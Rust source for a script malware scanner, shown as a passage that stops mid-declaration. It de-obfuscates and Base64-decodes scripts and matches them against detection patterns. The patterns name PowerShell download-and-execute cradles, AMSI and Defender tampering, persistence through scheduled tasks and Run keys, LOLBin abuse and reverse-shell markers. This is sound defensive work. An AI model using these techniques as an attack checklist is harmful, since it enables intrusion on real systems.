//! 脚本静态检测规则的 Rust 实现。
//!
//! 与 `dreamav/scan/scripts.py` 的 Python 规则集保持同一套信号 ID；Rust 侧
//! 负责真正的高频规则匹配、Base64 载荷解码和第二层载荷分析，Python 只做
//! 字节解码/格式闸门、证据权重合并与结果封装。共享库不可用时 Python 会
//! 自动回退到原有 Python 规则实现。
//!
//! 设计上合并了重复的 URL/下载/持久化检查，并把所有正则/关键词门控集中在
//! 一处，避免每个脚本重复编译正则。输出按首次命中顺序排列，去重后的权重
//! 计算仍在 Python 侧完成，保证规则元数据只有一份来源。

use std::borrow::Cow;
use std::sync::{Arc, LazyLock};

use base64::Engine;
use base64::engine::general_purpose::STANDARD as B64;
use regex::Regex;
use serde_json::{Value, json};

macro_rules! re_static {
    ($name:ident, $pat:literal) => {
        static $name: LazyLock<Regex> =
            LazyLock::new(|| Regex::new($pat).expect("scriptscan static regex must compile"));
    };
}

#[derive(Clone)]
struct Hit {
    id: &'static str,
    detail: String,
    decoded: bool,
}

fn hit(id: &'static str) -> Hit {
    Hit { id, detail: String::new(), decoded: false }
}

fn hit_detail(id: &'static str, detail: impl Into<String>) -> Hit {
    Hit { id, detail: detail.into(), decoded: false }
}

/// 可借用或共享拥有的字符串：根脚本已是小写且无需变换时三份视图都直接借用原文，
/// 省去整段 4MB 小写副本；需要改写时才分配并按 Arc 共享。
#[derive(Clone)]
enum SharedStr<'a> {
    Borrowed(&'a str),
    Shared(Arc<str>),
}

impl<'a> SharedStr<'a> {
    fn from_owned(text: String) -> Self {
        Self::Shared(Arc::from(text))
    }

    fn from_arc(text: Arc<str>) -> Self {
        Self::Shared(text)
    }
}

impl std::ops::Deref for SharedStr<'_> {
    type Target = str;

    fn deref(&self) -> &str {
        match self {
            Self::Borrowed(text) => text,
            Self::Shared(text) => text,
        }
    }
}

impl AsRef<str> for SharedStr<'_> {
    fn as_ref(&self) -> &str {
        self
    }
}

struct Ctx<'a> {
    /// 根脚本零拷贝借用调用方文本；解码载荷才持有 String，省去一次整段拷贝。
    text: Cow<'a, str>,
    /// 小写文本与被遮蔽后的规则文本在无需遮蔽时共享同一份底层文本，避免重复 4MB 副本。
    low: SharedStr<'a>,
    rule: SharedStr<'a>,
    /// 归一化文本无需改动时与 low/rule 共享底层文本；仅发生 BAT/PowerShell 还原、
    /// 不可见字符清理或字符串拼接合并时才单独分配。
    compact: SharedStr<'a>,
    /// 借用调用方的脚本类型标签，避免每次扫描都为 kind 分配一个 String。
    kind: &'a str,
    b64_blobs: Vec<String>,
    decoded_texts: Vec<String>,
}

fn contains_any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| hay.contains(needle))
}

fn floor_boundary(text: &str, mut index: usize) -> usize {
    index = index.min(text.len());
    while index > 0 && !text.is_char_boundary(index) {
        index -= 1;
    }
    index
}

fn ceil_boundary(text: &str, mut index: usize) -> usize {
    index = index.min(text.len());
    while index < text.len() && !text.is_char_boundary(index) {
        index += 1;
    }
    index
}

fn window_around(text: &str, start: usize, end: usize, before: usize, after: usize) -> &str {
    let a = floor_boundary(text, start.saturating_sub(before));
    let b = ceil_boundary(text, end.saturating_add(after).min(text.len()));
    &text[a..b]
}

fn window_after(text: &str, start: usize, max_bytes: usize) -> &str {
    let a = floor_boundary(text, start.min(text.len()));
    let b = ceil_boundary(text, a.saturating_add(max_bytes).min(text.len()));
    &text[a..b]
}

fn take_chars(text: &str, max_chars: usize) -> String {
    text.chars().take(max_chars).collect()
}

fn first_line(text: &str) -> &str {
    text.split('\n').next().unwrap_or(text)
}

fn line_around(text: &str, start: usize, end: usize) -> &str {
    let line_start = text[..start].rfind('\n').map(|idx| idx + 1).unwrap_or(0);
    let line_end = text[end..].find('\n').map(|idx| end + idx).unwrap_or(text.len());
    &text[line_start..line_end]
}

// ---------------------------------------------------------------------------
// 归一化 / Base64 / 文本识别
// ---------------------------------------------------------------------------

re_static!(
    RE_CONCAT_FRAG,
    r#"(?:"([^"\r\n]{1,1024})"|'([^'\r\n]{1,1024})')[ \t]*(?:\+|&)[ \t]*(?:"([^"\r\n]{1,1024})"|'([^'\r\n]{1,1024})')"#
);
re_static!(RE_LONG_B64, r"[A-Za-z0-9+/]{400,}={0,2}");
re_static!(RE_FIND_B64, r"[A-Za-z0-9+/]{160,}={0,2}");
re_static!(RE_B64_ARG, r"[A-Za-z0-9+/]{40,}={0,2}");

fn merge_concat_fragments(text: &str) -> Option<String> {
    if text.len() < 8
        || (!text.contains('+') && !text.contains('&'))
        || (!text.contains('"') && !text.contains('\''))
    {
        return None;
    }
    let mut current: Cow<'_, str> = Cow::Borrowed(text);
    let mut changed = false;
    for _ in 0..8 {
        let mut count = 0usize;
        let merged = RE_CONCAT_FRAG.replace_all(&current, |caps: &regex::Captures<'_>| {
            count += 1;
            let left = caps
                .get(1)
                .or_else(|| caps.get(2))
                .map(|m| m.as_str())
                .unwrap_or("");
            let right = caps
                .get(3)
                .or_else(|| caps.get(4))
                .map(|m| m.as_str())
                .unwrap_or("");
            format!("\"{left}{right}\"")
        });
        if count == 0 {
            break;
        }
        current = Cow::Owned(merged.into_owned());
        changed = true;
    }
    if changed {
        Some(current.into_owned())
    } else {
        None
    }
}

fn normalize<'a>(low: &'a str, kind: &str, merge_concat: bool) -> Cow<'a, str> {
    let mut out: Cow<'a, str> =
        if low.contains('\u{200b}') || low.contains('\u{feff}') || low.contains('\u{00ad}') {
            Cow::Owned(
                low.chars()
                    .filter(|ch| !matches!(ch, '\u{200b}' | '\u{feff}' | '\u{00ad}'))
                    .collect(),
            )
        } else {
            Cow::Borrowed(low)
        };
    if kind == "bat" && out.contains('^') {
        out = Cow::Owned(out.replace('^', ""));
    }
    if kind == "ps1" && out.contains('`') {
        let replaced = out
            .replace("`\r\n", " ")
            .replace("`\n", " ")
            .replace('`', "");
        out = Cow::Owned(replaced);
    }
    if merge_concat {
        if let Some(merged) = merge_concat_fragments(&out) {
            out = Cow::Owned(merged);
        }
    }
    out
}

fn lowercase_shared(text: &str) -> SharedStr<'_> {
    if text.is_ascii() {
        if text.bytes().any(|b| b.is_ascii_uppercase()) {
            SharedStr::from_owned(text.to_ascii_lowercase())
        } else {
            SharedStr::Borrowed(text)
        }
    } else {
        SharedStr::from_owned(text.to_lowercase())
    }
}

fn lowercase_owned_arc(mut text: String) -> Arc<str> {
    if text.is_ascii() {
        if text.bytes().any(|b| b.is_ascii_uppercase()) {
            text.make_ascii_lowercase();
        }
        Arc::from(text)
    } else {
        Arc::from(text.to_lowercase())
    }
}

fn lowercase_arc(text: &str) -> Arc<str> {
    if text.is_ascii() {
        Arc::from(text.to_ascii_lowercase())
    } else {
        Arc::from(text.to_lowercase())
    }
}

fn mask_long_base64(text: &str) -> String {
    RE_LONG_B64.replace_all(text, " <b64> ").into_owned()
}

fn find_base64_blobs(text: &str) -> Vec<String> {
    if text.len() < 160 {
        return Vec::new();
    }
    if !text.lines().any(|line| line.len() >= 160) {
        return Vec::new();
    }
    RE_FIND_B64
        .find_iter(text)
        .map(|m| m.as_str().to_string())
        .collect()
}

fn decode_base64(blob: &str) -> Vec<u8> {
    let pad = (4 - blob.len() % 4) % 4;
    let mut padded = String::with_capacity(blob.len() + pad);
    padded.push_str(blob);
    for _ in 0..pad {
        padded.push('=');
    }
    B64.decode(padded.as_bytes()).unwrap_or_default()
}

fn is_control_char(ch: char) -> bool {
    matches!(ch, '\u{0}'..='\u{8}' | '\u{b}' | '\u{c}' | '\u{e}'..='\u{1f}' | '\u{7f}')
}

fn is_nonprintable_char(ch: char) -> bool {
    matches!(
        ch,
        '\u{0}'..='\u{8}'
            | '\u{b}'
            | '\u{c}'
            | '\u{e}'..='\u{1f}'
            | '\u{7f}'..='\u{9f}'
            | '\u{fffd}'
    )
}

fn text_likeness(text: &str) -> bool {
    if text.trim().is_empty() {
        return false;
    }
    let sample: Vec<char> = text.chars().take(65536).collect();
    if sample.is_empty() {
        return false;
    }
    let controls = sample.iter().filter(|&&ch| is_control_char(ch)).count();
    if controls as f64 / sample.len() as f64 > 0.02 {
        return false;
    }
    let bad = sample.iter().filter(|&&ch| is_nonprintable_char(ch)).count();
    1.0 - bad as f64 / sample.len() as f64 >= 0.90
}

fn decode_utf16le(raw: &[u8]) -> String {
    let even = raw.len() & !1;
    let units: Vec<u16> = raw[..even]
        .chunks_exact(2)
        .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
        .collect();
    String::from_utf16_lossy(&units)
}

fn decode_utf16be(raw: &[u8]) -> String {
    let even = raw.len() & !1;
    let units: Vec<u16> = raw[..even]
        .chunks_exact(2)
        .map(|pair| u16::from_be_bytes([pair[0], pair[1]]))
        .collect();
    String::from_utf16_lossy(&units)
}

fn utf16_ascii_score(text: &str) -> usize {
    text.chars()
        .filter(|ch| ch.is_ascii_graphic() || matches!(ch, ' ' | '\r' | '\n' | '\t'))
        .count()
}

fn latin1(raw: &[u8]) -> String {
    raw.iter().map(|&byte| byte as char).collect()
}

fn payload_text(blob: &str) -> String {
    let raw = decode_base64(blob);
    if raw.is_empty() || raw.len() > 256 * 1024 {
        return String::new();
    }
    let zeros = raw.iter().filter(|&&b| b == 0).count();
    if zeros as f64 / raw.len() as f64 > 0.10 {
        // 恶意载荷可能用 UTF-16BE，也可能用 PowerShell 标准的 UTF-16LE；
        // 两种都试，按 ASCII 可读字符数选择，避免把 BE 解成 CJK 乱码后漏检。
        let mut chosen = String::new();
        let mut best = 0usize;
        for candidate in [decode_utf16le(&raw), decode_utf16be(&raw)] {
            if !text_likeness(&candidate) {
                continue;
            }
            let score = utf16_ascii_score(&candidate);
            if chosen.is_empty() || score > best {
                chosen = candidate;
                best = score;
            }
        }
        chosen
    } else {
        let text = match std::str::from_utf8(&raw) {
            Ok(valid) => valid.to_string(),
            Err(_) => latin1(&raw),
        };
        if text_likeness(&text) { text } else { String::new() }
    }
}

fn has_script_payload_tokens(text: &str) -> bool {
    let low = text.to_lowercase();
    contains_any(
        &low,
        &[
            "createobject",
            "powershell",
            "invoke-expression",
            "iex(",
            "iex ",
            "wscript",
            "cscript",
            "shell.application",
            "downloadstring",
            "downloadfile",
            "adodb.stream",
            "frombase64string",
            "execute(",
            "eval(",
            "regwrite",
            "reg.write",
            "currentversion\\run",
            "schtasks",
            "certutil",
            "bitsadmin",
        ],
    )
}

fn queue_decoded(decoded: &mut Vec<String>, payload: String) {
    if payload.is_empty() || decoded.len() >= 2 {
        return;
    }
    if decoded.iter().any(|item| item == &payload) {
        return;
    }
    decoded.push(payload);
}

fn base64_arguments(text: &str, anchor: &str) -> Vec<String> {
    // anchor 是 ASCII 关键词；在原文上用大小写不敏感正则定位，避免先 to_lowercase
    // 后非 ASCII 字符改变字节偏移导致窗口错位。最多检查 4 处 anchor、收集 2 段。
    let pattern = format!("(?i){}", regex::escape(anchor));
    let Ok(anchor_re) = Regex::new(&pattern) else {
        return Vec::new();
    };
    let mut payloads = Vec::new();
    for (index, m) in anchor_re.find_iter(text).enumerate() {
        if index >= 4 || payloads.len() >= 2 {
            break;
        }
        let window = window_after(text, m.end(), 4096);
        if let Some(found) = RE_B64_ARG.find(window) {
            let payload = payload_text(found.as_str());
            if !payload.is_empty() && !payloads.contains(&payload) {
                payloads.push(payload);
            }
            continue;
        }
        // 兼容 `$b = '...'; [Convert]::FromBase64String($b)` 写法：实参是
        // 变量时回溯变量赋值的 Base64 字面量，避免只解码直接字面量漏检。
        let Some(var_name) = base64_variable_reference(window) else {
            continue;
        };
        for blob in variable_base64_assignments(text, &var_name) {
            if payloads.len() >= 2 {
                break;
            }
            let payload = payload_text(&blob);
            if !payload.is_empty() && !payloads.contains(&payload) {
                payloads.push(payload);
            }
        }
    }
    payloads
}

re_static!(
    RE_B64_VAR_REF,
    r#"(?i)^\s*\(?\s*["']?\$?([a-z_][a-z0-9_]{1,40})\b"#
);

fn base64_variable_reference(window: &str) -> Option<String> {
    RE_B64_VAR_REF
        .captures(window)
        .and_then(|caps| caps.get(1))
        .map(|m| m.as_str().to_string())
}

fn variable_base64_assignments(text: &str, var_name: &str) -> Vec<String> {
    let pattern = format!(
        r#"(?i)(?:^|[\s;])(?:set\s+|dim\s+)?\$?{}\s*=\s*["']?([A-Za-z0-9+/=]{{40,}})"#,
        regex::escape(var_name)
    );
    let Ok(re) = Regex::new(&pattern) else {
        return Vec::new();
    };
    re.captures_iter(text)
        .take(2)
        .filter_map(|caps| caps.get(1).map(|m| m.as_str().to_string()))
        .collect()
}

// ---------------------------------------------------------------------------
// 行统计 / 字符码 / WSH 标记
// ---------------------------------------------------------------------------

const COMMON_VARS: &[&str] = &[
    "i", "j", "k", "n", "x", "y", "s", "p", "f", "v", "a", "b", "c", "d", "e", "file",
    "files", "folder", "path", "name", "value", "result", "count", "index", "item",
    "items", "args", "params", "temp", "tmp", "dir", "list", "text", "line", "lines",
    "data", "output", "input", "error", "status", "shell", "fso", "obj", "object",
    "key", "reg", "url", "cmd", "run",
];

fn randomish_var(name: &str) -> bool {
    let lowered = name.to_lowercase();
    if name.len() < 6 || COMMON_VARS.contains(&lowered.as_str()) {
        return false;
    }
    let core: String = name.chars().filter(|&c| c != '_' && c != '.').collect();
    if core.is_empty() || !core.chars().all(|c| c.is_ascii_alphabetic()) {
        return true;
    }
    if name != lowered {
        return true;
    }
    name.len() >= 10
}

struct LineStats {
    lines: usize,
    assign: f64,
    concat: f64,
    assigned: usize,
    random_assigned: usize,
}

fn line_stats(text: &str) -> LineStats {
    let mut lines: Vec<&str> = text.lines().filter(|line| !line.trim().is_empty()).collect();
    let total = lines.len().min(3000);
    lines.truncate(3000);
    let n = total;
    if n < 60 {
        return LineStats { lines: n, assign: 0.0, concat: 0.0, assigned: 0, random_assigned: 0 };
    }
    let mut assign = 0usize;
    let mut concat = 0usize;
    let mut assigned_names: Vec<String> = Vec::new();
    for line in lines {
        let stripped = line.trim();
        if stripped.contains(" & ") || stripped.contains(" + ") {
            concat += 1;
        }
        let Some(eq) = stripped.find('=') else {
            continue;
        };
        let head = stripped[..eq].trim();
        if head.is_empty() || head.starts_with('"') || head.starts_with('\'') || head.starts_with('(') {
            continue;
        }
        let Some(name) = head.split_whitespace().last() else {
            continue;
        };
        if name.is_empty() || !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '.') {
            continue;
        }
        if name.chars().next().is_some_and(|c| c.is_ascii_digit()) {
            continue;
        }
        let simple = name.rsplit('.').next().unwrap_or(name);
        assigned_names.push(simple.to_string());
        assign += 1;
    }
    let mut distinct: Vec<&str> = assigned_names.iter().map(String::as_str).collect();
    distinct.sort_unstable();
    distinct.dedup();
    let random_assigned = distinct.iter().filter(|name| randomish_var(name)).count();
    LineStats {
        lines: n,
        assign: assign as f64 / n as f64,
        concat: concat as f64 / n as f64,
        assigned: distinct.len(),
        random_assigned,
    }
}

re_static!(RE_CHR_CALL, r"(?i)\bchrw?\s*\(\s*([^)\r\n]{1,60})\)");
re_static!(RE_FROMCHAR, r"(?i)string\.fromcharcode\s*\(\s*([^)\r\n]{1,80})\)");

fn is_trivial_chr(arg: &str) -> bool {
    matches!(arg, "9" | "10" | "13" | "32" | "34" | "39")
}

fn is_vb_trivial(arg: &str) -> bool {
    matches!(
        arg,
        "vbcr"
            | "vblf"
            | "vbcrlf"
            | "vbnewline"
            | "vbtab"
            | "vbquote"
            | "vbnullchar"
    )
}

fn is_trivial_char_code(arg: &str) -> bool {
    let lower = arg.to_ascii_lowercase();
    let code = if let Some(hex) = lower.strip_prefix("0x") {
        u32::from_str_radix(hex, 16).ok()
    } else {
        lower.parse::<u32>().ok()
    };
    matches!(code, Some(9 | 10 | 13 | 32 | 34 | 39))
}

fn nontrivial_chr_count(text: &str) -> usize {
    let mut count = 0usize;
    for caps in RE_CHR_CALL.captures_iter(text) {
        let arg = caps.get(1).map(|m| m.as_str().trim().to_lowercase()).unwrap_or_default();
        if arg.is_empty() || is_trivial_chr(&arg) || is_vb_trivial(&arg) {
            continue;
        }
        count += 1;
    }
    for caps in RE_FROMCHAR.captures_iter(text) {
        let raw = caps.get(1).map(|m| m.as_str()).unwrap_or("");
        let args: Vec<&str> = raw.split(',').map(str::trim).filter(|p| !p.is_empty()).collect();
        if args.len() <= 2 && args.iter().any(|part| is_trivial_chr(part)) {
            continue;
        }
        count += 1;
    }
    for caps in RE_PS_CHAR_CAST.captures_iter(text) {
        if let Some(arg) = caps.get(1) {
            if !is_trivial_char_code(arg.as_str()) {
                count += 1;
            }
        }
    }
    count
}

re_static!(RE_WSH_WSCRIPT, r"wscript\s*(?:\.|\.exe\b)");
re_static!(RE_WSH_CSCRIPT, r"cscript\.exe\b");
re_static!(RE_WSH_WSHSHELL, r"\bwshshell\b");
re_static!(
    RE_WSH_ACTIVEX,
    r#"new\s+activexobject\s*\(\s*["'](?:wscript\.shell|wscript\.network|scripting\.filesystemobject|shell\.application|adodb\.stream|msxml2\.xmlhttp)"#
);
re_static!(
    RE_WSH_CREATEOBJECT,
    r#"createobject\s*\(\s*["'](?:wscript\.shell|wscript\.network|scripting\.filesystemobject|shell\.application|adodb\.stream)"#
);
re_static!(RE_WSH_SHELLAPP, r"shell\.application\s*[.)]");

fn has_wsh_markers(low: &str) -> bool {
    let markers: [(&str, &LazyLock<Regex>); 6] = [
        ("wscript", &RE_WSH_WSCRIPT),
        ("cscript", &RE_WSH_CSCRIPT),
        ("wshshell", &RE_WSH_WSHSHELL),
        ("activexobject", &RE_WSH_ACTIVEX),
        ("createobject", &RE_WSH_CREATEOBJECT),
        ("shell.application", &RE_WSH_SHELLAPP),
    ];
    for (token, pattern) in markers {
        let mut cursor = 0usize;
        let mut attempts = 0usize;
        while attempts < 8 {
            let Some(rel) = low[cursor..].find(token) else {
                break;
            };
            let index = cursor + rel;
            let window = window_around(low, index, index + token.len(), 12, 64);
            if pattern.is_match(window) {
                return true;
            }
            attempts += 1;
            cursor = ceil_boundary(low, index + token.len());
            if cursor >= low.len() {
                break;
            }
        }
    }
    false
}

// ---------------------------------------------------------------------------
// 规则正则（集中声明，首次调用统一编译）
// ---------------------------------------------------------------------------

re_static!(RE_URL, r#"(?:https?|ftp)://[^\s"'<>]+"#);
re_static!(RE_IEX, r"\b(?:iex|invoke-expression)\b");
re_static!(
    RE_PS_HIDDEN,
    r"(?:\s-w(?:indowstyle)?\s+(?:hidden|h)\b|-nop\b|-noprofile\b|-executionpolicy\s+bypass\b|-ep\s+bypass\b)"
);
re_static!(
    RE_PS_DOWNLOAD_TOKENS,
    r"downloadstring|downloadfile|downloaddata|invoke-webrequest|invoke-restmethod|start-bitstransfer|net\.webclient|httpclient"
);
re_static!(
    RE_PS_DOWNLOAD_ALIASES,
    r"(?:^|[\s;|&(])(?:iwr|irm)(?:[\s;|&)(]|$)"
);
re_static!(
    RE_PS_DOWNLOAD_SHELL_ALIASES,
    r"(?:^|[\s;|&(])(?:curl|wget)(?:[\s;|&)]|$)"
);
re_static!(
    RE_ASSEMBLY_LOAD,
    r"\[reflection\.assembly\]::(?:load|loadfrom|loadwithpartialname)"
);
re_static!(
    RE_AMSI_TOKEN,
    r"amsi(?:context|session|scanbuffer|opensession|initialize|uninitialize|notify|\.dll)"
);
re_static!(
    RE_AMSI_ACTION,
    r"\b(?:getfield|setvalue|bindingflags|nonpublic|virtualprotect|writeprocessmemory|getprocaddress|loadlibrary|dllimport|memorystream|reflection\.emit|marshal)\b"
);
re_static!(
    RE_AMSI_REFLECT_TYPES,
    r"\[\s*ref(?:lection\.assembly)?\s*\]\s*[\.:]{1,2}\s*(?:assembly\s*\.\s*)?gettypes\s*\("
);
re_static!(RE_WORD_GETFIELDS, r"\bgetfields\b");
re_static!(RE_WORD_NONPUBLIC, r"\bnonpublic\b|\bbindingflags\b");
re_static!(RE_WORD_AMSICTX, r"\bcontext\b|\biutils\b");
re_static!(RE_MPPREFERENCE, r"(?:set|add)-mppreference\b");
re_static!(RE_MP_EXCLUSION, r"-exclusion(?:path|process|extension|ipaddress)?\b");
re_static!(
    RE_MP_DISABLE,
    r"-disable(?:realtimemonitoring|behaviormonitoring|ioavprotection|scriptscanning|blockatfirstseen|archivescanning|emailscanning|removabledrivescanning|scanningnetworkfiles)\b"
);
re_static!(
    RE_MP_STRONG,
    r#"-mapsreporting\s+["']?(?:disabled|0)\b|-submitsamplesconsent\s+["']?(?:neversend|2)\b|-puaprotection\s+["']?(?:disabled|0)\b"#
);
re_static!(RE_MP_FALSE_TAIL, r#"^[\s:=]*["']?\$?(?:false|0)\b"#);
re_static!(RE_MARSHAL_MEMORY, r"virtualalloc|allochglobal|writeprocessmemory|ntallocatevirtualmemory");
re_static!(RE_MARSHAL_COPY, r"marshal[^\r\n]{0,24}\bcopy\b");
re_static!(
    RE_MARSHAL_EXEC,
    r"createthread|createremotethread|getdelegateforfunctionpointer|callwindowproc|queueuserapc|ntcreatethread"
);
re_static!(RE_MARSHAL_PTR, r"ptrtostring(?:bstr|ansi|auto)?|securestringtobstr");
const PS_ENCODED_SWITCH: &str = r"(?:-encodedcommand|-encodedcomman|-encodedcomma|-encodedcomm|-encodedcom|-encodedco|-encodedc|-encoded|-encode|-encod|-enco|-enc|-en|-ec|-e)";
static RE_ENCODED_CMD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(&format!(
        r#"(?i)(?:^|\s){PS_ENCODED_SWITCH}\b[\s:]+["']?([A-Za-z0-9+/=]{{40,}})"#
    ))
    .expect("encoded command regex")
});
static RE_ENCODED_VAR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(&format!(
        r#"(?i)(?:^|\s){PS_ENCODED_SWITCH}\b[\s:]+["']?\$([A-Za-z_][A-Za-z0-9_]{{0,40}})"#
    ))
    .expect("encoded var regex")
});
static RE_ENCODED_SWITCH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(&format!(r"(?i)(?:^|\s){PS_ENCODED_SWITCH}\b")).expect("encoded switch regex")
});
re_static!(RE_WATCHDOG_LABEL, r"(?m)^\s*:([A-Za-z0-9_.-]{2,})");
re_static!(RE_WATCHDOG_GOTO, r"\bgoto\s+([A-Za-z0-9_.-]+)");
re_static!(
    RE_WATCHDOG_WAIT,
    r"\b(?:timeout\s+/t\s+\d+|ping\s+(?:-n\s+\d+\s+)?(?:localhost|127\.0\.0\.1)|choice\s+/t)\b"
);
re_static!(RE_WATCHDOG_POLL_FLAG, r"(?:pid\s+eq|errorlevel|/fi\s+)");
re_static!(RE_SC_START, r"\bsc(?:\.exe)?\s+(?:start|create|config)\b");
re_static!(RE_NET_START, r"\bnet\s+start\b");
re_static!(RE_SCHTASKS_CREATE, r"/create\b");
re_static!(
    RE_SCHTASKS_SYSTEM,
    r#"/ru\s+["']?(?:system|nt\s+authority\\+system)\b|/rl\s+["']?highest\b|-user\s+["']?(?:system|nt\s+authority\\+system)\b|-runlevel\s+highest"#
);
re_static!(RE_SCHTASKS_TR, r"/tr\s+");
re_static!(
    RE_SCHTASKS_TR_SPLIT,
    r"\s/(?:ru|rl|sc|mo|tn|tr|st|ri|du|z|f|it|ec)\b"
);
re_static!(
    RE_SCHEDULED_TEMP,
    r#"(?:%temp%|%tmp%|%appdata%|%localappdata%|users\\+public|\\+appdata\\+|/tmp/|\$env:(?:temp|tmp|appdata|localappdata|programdata))[^\s"']*\.(?:exe|dll|scr|ps1|vbs|js|hta|bat|cmd)\b"#
);
re_static!(RE_HAS_HTA, r"\.hta\b");
re_static!(
    RE_SCHEDULED_TARGET,
    r"\b(?:powershell(?:\.exe)?|pwsh(?:\.exe)?|mshta(?:\.exe)?|wscript(?:\.exe)?|cscript(?:\.exe)?|certutil(?:\.exe)?|bitsadmin(?:\.exe)?|regsvr32(?:\.exe)?|rundll32(?:\.exe)?)\b"
);
re_static!(
    RE_SCHEDULED_RISK,
    r"(?:^|\s)-w(?:indowstyle)?\s+(?:hidden|h)\b|-nop(?:rofile)?\b|-executionpolicy\s+bypass\b|-ep\s+bypass\b|\biex\b|invoke-expression|downloadstring|downloadfile|frombase64"
);
re_static!(RE_SCHEDULED_REMOTE_TOOL, r"\b(?:mshta|regsvr32|certutil|bitsadmin)\b");
re_static!(RE_REGISTER_TASK, r"register-scheduledtask\b");
re_static!(
    RE_TASK_USER,
    r#"-(?:user|runlevel)\s+["']?(?:system|nt\s+authority\\+system|highest)"#
);
re_static!(RE_TASK_ACTION, r"(?:new-scheduledtaskaction|register-scheduledtask)\b");
re_static!(RE_CERT_URL, r"-urlcache\b|-verifyctl\b");
re_static!(RE_CERT_DECODE, r"-decode\b|-decodehex\b");
re_static!(RE_BITS_TRANSFER, r"/transfer\b");
re_static!(
    RE_BITS_NOTIFY,
    r"\bbitsadmin(?:\.exe)?\b[^\n]{0,260}/setnotifycmdline\b"
);
re_static!(RE_HTA_OR_PROTO, r"\.hta\b|vbscript:|javascript:");
re_static!(RE_REGSVR_REMOTE, r"/i:https?://");
re_static!(RE_MSI_REMOTE, r#"/i\s+["']?https?://"#);
re_static!(
    RE_RUNDLL32_SCRIPT,
    r"\brundll32(?:\.exe)?\b[^\n]{0,160}(?:javascript\s*:|vbscript\s*:|mshtml|runhtmlapplication|shellexec_rundll|shell32\.dll,\s*shellexec)"
);
re_static!(
    RE_HTTP_OBJECT,
    r"(?:msxml2?\.xmlhttp|microsoft\.xmlhttp|winhttp\.winhttprequest)"
);
re_static!(RE_HTTP_METHOD, r#"\.(?:open|send)\b\s*(?:\(|["'])"#);
re_static!(RE_STREAM_WRITE, r"savetofile|\bwrite\b");
re_static!(
    RE_STREAM_PATH,
    r#"%temp%|%tmp%|%appdata%|%localappdata%|%programdata%|users\\public|appdata\\local|programdata|\\temp\\|/tmp/|\.exe\b|\.dll\b|\.scr\b|\.vbs\b|\.js\b|\.bat\b"#
);
re_static!(
    RE_USER_WRITABLE,
    r#"%temp%|%tmp%|%appdata%|%localappdata%|%programdata%|users\\public|appdata\\local|\\programdata\\|gettemp(?:path|folder)|getspecialfolder\s*\(\s*2\s*\)|\$env:(?:temp|tmp|appdata|localappdata|programdata)"#
);
re_static!(
    RE_DOWNLOAD_ACTION,
    r"\.open\s*\(|\.send\s*\(|savetofile|\bwrite\b|certutil|bitsadmin|curl|wget|invoke-webrequest|download"
);
re_static!(
    RE_EXEC_PRIMITIVE,
    r"(?:shell\.run|start-process|\.run\s*\(|cmd(?:\.exe)?\s*/c\s+start|start\s+/min|%comspec%)"
);
re_static!(
    RE_TEMP_TARGET,
    r"[\w.\-]+\.(?:exe|vbs|js|bat|hta|ps1|vbe|jse|wsf|cmd|scr)\b"
);
re_static!(
    RE_HIDDEN_EXEC_RUN,
    r"\.[ \t]*run\b[^\r\n]{0,300}?,[ \t]*0\b"
);
re_static!(
    RE_HIDDEN_EXEC_WINDOW,
    r"-windowstyle[ \t]+(?:hidden|h)\b|[ \t]-w[ \t]+(?:hidden|h)\b"
);
re_static!(
    RE_HIDDEN_EXEC_START,
    r#"\bstart[ \t]+(?:"[^"]*"[ \t]+)?/(?:min|b)\b"#
);
re_static!(RE_RUN_KEY, r"currentversion\\+(?:run|runonce)\b");
re_static!(
    RE_REG_WRITE,
    r"\breg(?:\.exe)?\s+(?:add|delete)\b|reg\.?write\b|(?:set|new)-itemproperty"
);
re_static!(
    RE_RUN_KEY_SUSPICIOUS,
    r#"%temp%|%tmp%|%appdata%|%localappdata%|users\\public|programdata|https?://|wscript|cscript|mshta|powershell|\.vbs\b|\.js\b|\.hta\b|\.bat\b"#
);
re_static!(
    RE_USERS_WRITABLE,
    r#"%temp%|%tmp%|%appdata%|%localappdata%|users\\public|programdata|getspecialfolders?\s*\(\s*(?:1|2)\s*\)|getspecialfolder"#
);
re_static!(RE_SCRIPT_EXT, r"\.vbs\b|\.js\b|\.hta\b|\.bat\b");
re_static!(
    RE_COPY_ACTION,
    r"copyfile|\.copy\s|\.write\b|savetofile|createfile|createfolder"
);
re_static!(
    RE_STARTUP_PATH,
    r#"start menu\\+programs\\+startup|shell:startup|specialfolders?\s*\(\s*["']startup|getfolderpath\s*\(\s*["']startup"#
);
re_static!(
    RE_STARTUP_ACTION,
    r"\b(?:copy|xcopy|move|createobject|\.copy\s|copyfile|\.lnk|set-content|out-file|add-content)\b"
);
re_static!(RE_HIDDEN_ATTR, r"attrib\s+\+h\b|attributes\s*=.*\bor\s+2|\+h\b");
re_static!(RE_SHORTCUT_CREATE, r"createshortcut");
re_static!(RE_SHORTCUT_SAVE, r"\.save\s*(?:\(\s*\))?");
re_static!(
    RE_SHORTCUT_TARGET,
    r#"(?:targetpath|target)\s*[:=][^\r\n]{0,220}?(?:powershell|pwsh|cmd(?:\.exe)?|mshta|wscript|cscript|rundll32|regsvr32|https?://|%temp%|%tmp%|%appdata%|%localappdata%|users\\+public|\\+temp\\+|\\+programdata\\+|\$env:(?:temp|tmp|appdata|localappdata|programdata|public))"#
);
re_static!(
    RE_SHORTCUT_ARGS,
    r"(?:arguments|args)\s*[:=][^\r\n]{0,260}?(?:-enc|-encodedcommand|-w(?:indowstyle)?\s+hidden|-nop\b|-ep\s+bypass|frombase64|downloadstring|iex\b|https?://|vssadmin|bcdedit|schtasks|mshta|regsvr32|rundll32)"
);
re_static!(RE_TCP_STREAM, r"\.(?:getstream|connect(?:async)?)\s*\(");
re_static!(
    RE_TCP_EXEC,
    r"\b(?:iex|invoke-expression|cmd(?:\.exe)?\s*/c|powershell(?:\.exe)?|pwsh(?:\.exe)?|/bin/(?:ba)?sh|bash\s+-i|sh\s+-i)\b"
);
re_static!(
    RE_TCP_IO,
    r"\.(?:read|readline|readtoend|write|writeline)\w*\s*\(|streamreader|streamwriter"
);
re_static!(RE_SOCKET_CONNECT, r"\.connect(?:async)?\s*\(");
re_static!(RE_SOCKET_SEND, r"\.(?:send|receive)\w*\s*\(");
re_static!(
